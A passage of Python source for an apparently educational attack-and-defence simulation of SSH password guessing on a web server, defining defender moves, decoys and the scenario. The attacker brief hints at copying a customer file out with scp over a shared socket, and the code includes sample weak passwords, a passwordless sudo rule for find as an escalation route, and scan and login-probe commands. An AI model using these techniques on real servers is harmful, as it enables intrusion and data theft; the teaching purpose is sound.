            "Fail2Ban refuses SSH traffic from the banned address. It is quick, "
            "but the attacker can return from a different one."
        ),
        prevention="Let Fail2Ban ban addresses by itself after a few failures.",
    ),
    Move(
        id="firewall_block",
        check_typed=_check_address,
        typed=("ufw deny|reject|drop from", "iptables|nft DROP|REJECT|drop|reject"),
        side="defender",
        title="Block the address at the firewall",
        seconds=45,
        available=lambda w: bool(_unblocked(w)) and w.defender.open_to_everyone(),
        run=_firewall_block,
        weight=lambda w: 2,
        why="The firewall can drop everything from this address, not only SSH.",
        next_step="Check whether the attacker still has a session open.",
        guide=(
            "Drops new connections from the known attacking address. A session that is already open carries on. It "
            "fixes no weakness, and the attacker may return from another address."
        ),
        lesson=(
            "The firewall drops new connections from the address. A session that is "
            "already open carries on, because it was allowed before the rule existed."
        ),
        prevention="Combine a block with closing any session from the same address.",
    ),
    Move(
        id="keys_only",
        typed=("echo|printf|sed|tee ~*passwordauthentication*no* *ssh*",),
        side="defender",
        title="Turn off password logins",
        seconds=240,
        vulnerabilities=("weak_password", "password_only"),
        available=lambda w: w.defender_knows.attack_seen and w.defender.password_logins,
        run=_keys_only,
        weight=lambda w: 1.2 if w.defender_knows.accepted_logins_from else 0.6,
        why="Without password logins there is nothing left to guess.",
        next_step="Check whether anyone got in before this change.",
        guide=(
            "Makes guessed and stolen passwords useless from every address. It does not stop a planted "
            "key or close open sessions, and someone who is root in an open session can still take the file."
        ),
        lesson=(
            "With passwords off, SSH accepts only keys, which cannot be guessed. "
            "People who are already logged in stay logged in."
        ),
        prevention="Make this the starting setup on every server.",
    ),
    Move(
        id="office_only",
        typed=(f"ufw allow {OFFICE}", "ufw delete allow *22*|ssh|OpenSSH"),
        side="defender",
        title="Allow SSH from the office only",
        seconds=240,
        vulnerabilities=("open_ssh",),
        available=lambda w: w.defender_knows.attack_seen and w.defender.open_to_everyone(),
        run=_office_only,
        weight=lambda w: 2,
        why="Nobody outside the office needs SSH on this server.",
        next_step="Close anything the attacker already has open.",
        guide=(
            "Refuses new SSH connections from every outside address, so neither a stolen password nor a planted key "
            "can be used from there. It does not close open sessions, and someone who is root in one can still take the file."
        ),
        lesson=(
            "The firewall now accepts SSH only from the office network. Changing address "
            "no longer helps the attacker, but open sessions carry on."
        ),
        prevention="Never leave SSH open to the whole internet, even for a short time.",
    ),
    Move(
        id="lock_account",
        typed=(f"passwd -l|--lock {USER}", f"usermod -L|--lock {USER}", f"loginctl terminate-user {USER}", f"pkill|killall -u {USER}"),
        side="defender",
        title="Lock the account and close its sessions",
        seconds=60,
        vulnerabilities=("weak_password",),
        available=lambda w: bool(w.defender_knows.accepted_logins_from) and not _account(w).locked,
        run=_lock_account,
        weight=lambda w: 5,
        why=f"The {USER} account is in the wrong hands, so nobody should be able to use it.",
        next_step="Find out what they did while they were inside.",
        guide=(
            "Stops this account's password and closes its open sessions, including a root shell opened inside one. A "
            "key planted on the root account still works."
        ),
        lesson=(
            "Locking stops the password from working, and closing the sessions throws the "
            "attacker out. A planted key on another account would still work."
        ),
        prevention="Give shared accounts strong, unique passwords or remove them.",
    ),
    Move(
        id="remove_sudo_rule",
        typed=(f"rm *sudoers.d/{USER}", "sed *sudoers*"),
        side="defender",
        title="Remove the unsafe administrator rule",
        seconds=120,
        vulnerabilities=("sudo_rule",),
        available=lambda w: (
            w.defender_knows.root_shell_seen and bool(_account(w).sudo_without_password)
        ),
        run=_remove_sudo_rule,
        weight=lambda w: 5,
        why="This rule is how they became root. It has to go.",
        next_step="Look for a backdoor, because they had full control.",
        guide=(
            "Takes away the rule that gives root, and closes the account's sessions. It does not undo what was already "
            "done as root, such as a planted key."
        ),
        lesson=(
            "Without the rule, the account cannot become root. Closing the session also "
            "closes the root shell that was opened inside it."
        ),
        prevention="Review sudo rules often and remove any that skip the password.",
    ),
    Move(
        id="remove_key",
        typed=("sed|rm *root/.ssh/authorized_keys",),
        side="defender",
        title="Delete the planted key",
        seconds=60,
        available=lambda w: w.defender_knows.backdoor_seen and KEY_LABEL in w.defender.root_keys,
        run=_remove_key,
        weight=lambda w: 10,
        why="As long as this key is here, they can walk back in as root.",
        next_step="Stop root logins over SSH completely.",
        guide="Deletes the unknown key and closes root's sessions. Someone who becomes root again could add another.",
        lesson=(
            "Deleting the key closes the backdoor, and closing root's sessions removes "
            "anyone who already used it."
        ),
        prevention="Get an alert whenever authorized_keys changes.",
    ),
    Move(
        id="no_root_login",
        typed=("echo|printf|sed|tee ~*permitrootlogin*no* *ssh*",),
        side="defender",
        title="Turn off root logins over SSH",
        seconds=180,
        vulnerabilities=("root_keys",),
        available=lambda w: (
            (w.defender_knows.root_shell_seen or w.defender_knows.backdoor_seen)
            and w.defender.root_key_logins
        ),
        run=_no_root_login,
        weight=lambda w: 4,
        why="Nobody should log in as root directly, whatever key they have.",
        next_step="Protect the data itself.",
        guide=(
            "Refuses root over SSH, whatever key is used, so a planted key stops working even before it is deleted. "
            "Open sessions stay open."
        ),
        lesson=(
            "SSH now refuses root, even with a valid key. "
            "A planted key becomes useless, though it should still be deleted."
        ),
        prevention="Have administrators log in as themselves and use sudo.",
    ),
    Move(
        id="encrypt_backup",
        typed=("gpg -c|--symmetric|-e|--encrypt|--recipient *customers.sql", "openssl enc *customers.sql", "age *customers.sql"),
        side="defender",
        title="Encrypt the customer backup",
        seconds=600,
        vulnerabilities=("plain_backup",),
        available=lambda w: (
            bool(w.defender_knows.accepted_logins_from) and not w.defender.secret_encrypted
        ),
        run=_encrypt_backup,
        weight=lambda w: 1.5 if w.defender_knows.root_shell_seen else 0.5,
        why="If they do reach the file, it should be useless to them.",
        next_step="Go back to removing the attacker.",
        guide=(
            "Makes the customer file useless to a thief, even one who is still inside. It does not remove the attacker "
            "or close a way in."
        ),
        lesson=(
            "An encrypted file cannot be read without its passphrase, "
            "so stealing it gains the attacker nothing."
        ),
        prevention="Encrypt backups when they are made and store them somewhere else.",
    ),
)


DECOYS = (
    decoy(
        id="look_up_owner",
        side="attacker",
        title="Look up who owns the address",
        command=f"whois {TARGET}",
        output="NetName: TEST-NET-2\nOrgName: Example Hosting",
        summary="The record names a hosting company. It says nothing about a way in.",
        lesson="Public records are quiet to read, but they do not bring the attacker closer to a login.",
        typed=("whois",),
    ),
    decoy(
        id="scan_website",
        side="attacker",
        title="Scan the website for known holes",
        command=f"nikto -h http://{TARGET}",
        output="+ Server: nginx/1.24.0\n+ 0 item(s) reported on remote host",
        summary="The website is a plain page with nothing to attack.",
        lesson="The weakness on this server is its login, so time spent on the website is lost.",
        typed=("nikto",),
        seconds=600,
    ),
    decoy(
        id="try_empty_root",
        side="attacker",
        title="Try root with no password",
        command=f"ssh -o PreferredAuthentications=none root@{TARGET}",
        output=f"root@{TARGET}: Permission denied (publickey,password).",
        summary="The server refused. It never lets root in without a key.",
        lesson="Servers have refused empty root passwords for many years, so this almost never works.",
        typed=(f"ssh *none* root@{TARGET}",),
    ),
    decoy(
        id="restart_ssh",
        side="defender",
        title="Restart the SSH service",
        command="sudo systemctl restart ssh",
        output="",
        summary="SSH restarted with the same settings. Open sessions stayed open.",
        lesson="A restart changes no setting and closes no session, so the attacker does not even notice it.",
        typed=("systemctl|service restart ssh|sshd|ssh.service",),
    ),
    decoy(
        id="update_packages",
        side="defender",
        title="Install software updates",
        command="sudo apt upgrade -y",
        output="0 upgraded, 0 newly installed, 0 to remove.",
        summary="Everything was already up to date.",
        lesson="Updates are a good habit, but this attack uses a weak password and unsafe settings, not old software.",
        typed=("apt|apt-get upgrade|update|full-upgrade|dist-upgrade",),
        seconds=300,
    ),
    decoy(
        id="check_disk",
        side="defender",
        title="Check the disk space",
        command="df -h /",
        output="Filesystem  Size  Used Avail Use% Mounted on\n/dev/sda1    40G   11G   27G  29% /",
        summary="There is plenty of space. This says nothing about intruders.",
        lesson="Disk space does not show who is on the server or what they changed.",
        typed=("df",),
    ),
)


def situation(w: SshWorld, side: Side) -> list[str]:
    return _attacker_situation(w) if side == "attacker" else _defender_situation(w)


def _attacker_situation(w: SshWorld) -> list[str]:
    k, session, facts = w.attacker_knows, w.attacker_session, []
    if w.attacker.address in k.unreachable:
        facts.append(f"The server no longer answers your address, {w.attacker.address}.")
        facts.append(f"You have {len(w.attacker.spare_addresses)} other addresses left.")
    if session:
        facts.append(f"You have an open session as {session.login} on the server.")
        if session.acting_as == "root" and session.login != "root":
            facts.append("In that session you act as root.")
    elif k.sudo_rule or k.backdoor_planted:
        facts.append("Your session on the server was closed.")
    if k.password:
        facts.append(f"You know the password for {USER}: {k.password}.")
    if k.passwords_refused:
        facts.append("The server no longer lets you in with a password.")
    if k.backdoor_planted:
        facts.append("Your planted key was refused." if k.backdoor_refused else "Your key is planted in the root account.")
    if w.attacker.copied:
        facts.append(f"You have {w.attacker.copied:.0%} of the customer file.")
    if k.file_unreadable:
        facts.append("Only an encrypted copy of the customer file is left.")
    return facts


def _defender_situation(w: SshWorld) -> list[str]:
    k, d, facts = w.defender_knows, w.defender, []
    if k.accepted_logins_from:
        facts.append(f"Someone got in from {join(k.accepted_logins_from)}.")
    elif k.failed_logins_from:
        facts.append(f"{join(k.failed_logins_from)} is guessing passwords.")
    elif k.probe_seen:
        facts.append("A stranger connected and left.")
    if k.root_shell_seen:
        facts.append("The attacker became root.")
    if k.backdoor_seen and KEY_LABEL in d.root_keys:
        facts.append("An unknown key can open the root account.")
    if k.blocked:
        facts.append(f"You blocked {join(k.blocked)}.")
    done = [
        (not d.password_logins, "SSH ignores passwords."),
        (not d.open_to_everyone(), "Only the office can reach SSH."),
        (_account(w).locked, f"{USER} is locked."),
        (not _account(w).sudo_without_password, "The unsafe administrator rule is gone."),
        (not d.root_key_logins, "Root cannot log in over SSH."),
        (d.secret_encrypted, "The customer backup is encrypted."),
    ]
    return facts + [text for yes, text in done if yes]


def evidence(w: SshWorld) -> set[str]:
    k = w.defender_knows
    found = {
        "scan": k.probe_seen or k.attack_seen,
        "guess": bool(k.failed_logins_from),
        "login": bool(k.accepted_logins_from),
        "admin": k.root_shell_seen,
        "backdoor": k.backdoor_seen,
    }
    return {stage for stage, seen in found.items() if seen}


def new_world(rng: random.Random) -> SshWorld:
    passwords = ("sunshine1", "deploy123", "welcome1", "qwerty2024")
    return SshWorld(
        defender=DefenderMachine(
            hostname="web01",
            address=TARGET,
            accounts={
                USER: Account(
                    USER,
                    password=rng.choice(passwords),
                    weak_password=True,
                    sudo_without_password=["/usr/bin/find"],
                )
            },
            firewall=[FirewallRule("allow", port=22), FirewallRule("allow", port=80)],
            office_network=OFFICE,
            secret_file=SECRET,
            services={22: ("ssh", "OpenSSH 9.6p1 Ubuntu"), 80: ("http", "nginx 1.24.0")},
        ),
        attacker=AttackerMachine(pick_addresses(rng, (2, 3, 3)), guesses_needed=rng.choice((1, 1, 1, 2))),
    )


SCENARIO = Scenario(
    id="ssh-password-guessing",
    name="SSH password guessing",
    summary=(
        "An attacker guesses a weak password on a web server, takes over the machine "
        "and goes after a customer file."
    ),
    attacker_goal="Copy the customer file from the server.",
    defender_goal=(
        "Notice the attack, get the attacker out, close every way back in "
        "and keep the customer file safe."
    ),
    asset="Customer file",
    attacker_brief=(
        f"Your target is a Linux web server at {TARGET}. It may accept logins over SSH. "
        f"{USER} is a common account name. The customer file is {SECRET}. "
        f"Your SSH client keeps an open connection at {SOCKET}, which scp can share with -o ControlPath."
    ),
    defender_brief=(
        f"You look after web01, a Linux web server. Staff log in over SSH from the office network, {OFFICE}, "
        f"and an account called {USER} publishes the website. The customer backup is {SECRET}. "
        f"Site settings for SSH go in {HARDENING}."
    ),
    situation=situation,
    evidence=evidence,
    stages=(
        Stage("scan", "Scan"),
        Stage("guess", "Guess"),
        Stage("login", "Log in"),
        Stage("admin", "Become admin"),
        Stage("backdoor", "Backdoor"),
        Stage("steal", "Steal data"),
    ),
    vulnerabilities=(
        Vulnerability(
            "open_ssh",
            "SSH open to everyone",
            "Any address on the internet can reach the login service.",
            lambda w: w.defender.open_to_everyone(),
        ),
        Vulnerability(
            "weak_password",
            "Weak password",
            f"The {USER} account uses a common password, and nothing limits guessing.",
            lambda w: _account(w).weak_password and _password_works(w),
        ),
        Vulnerability(
            "password_only",
            "Password is enough to log in",
            "SSH asks for nothing besides a password.",
            lambda w: w.defender.password_logins,
        ),
        Vulnerability(
            "sudo_rule",
            "Unsafe administrator rule",
            f"{USER} can run find as root without a password.",
            lambda w: bool(_account(w).sudo_without_password),
        ),
        Vulnerability(
            "root_keys",
            "Root accepts SSH keys",
            "Anyone with a listed key can log in directly as root.",
            lambda w: w.defender.root_key_logins,
        ),
        Vulnerability(
            "plain_backup",
            "Unencrypted backup",
            "The customer file can be read by anyone who gets root.",
            lambda w: not w.defender.secret_encrypted,
        ),
    ),
    moves=ATTACKER_MOVES + DEFENDER_MOVES + DECOYS,
    delays=(1, 1, 1, 1),
    cleanup_turns=9,
    new_world=new_world,
    attacker_has_way_in=attacker_has_way_in,
)
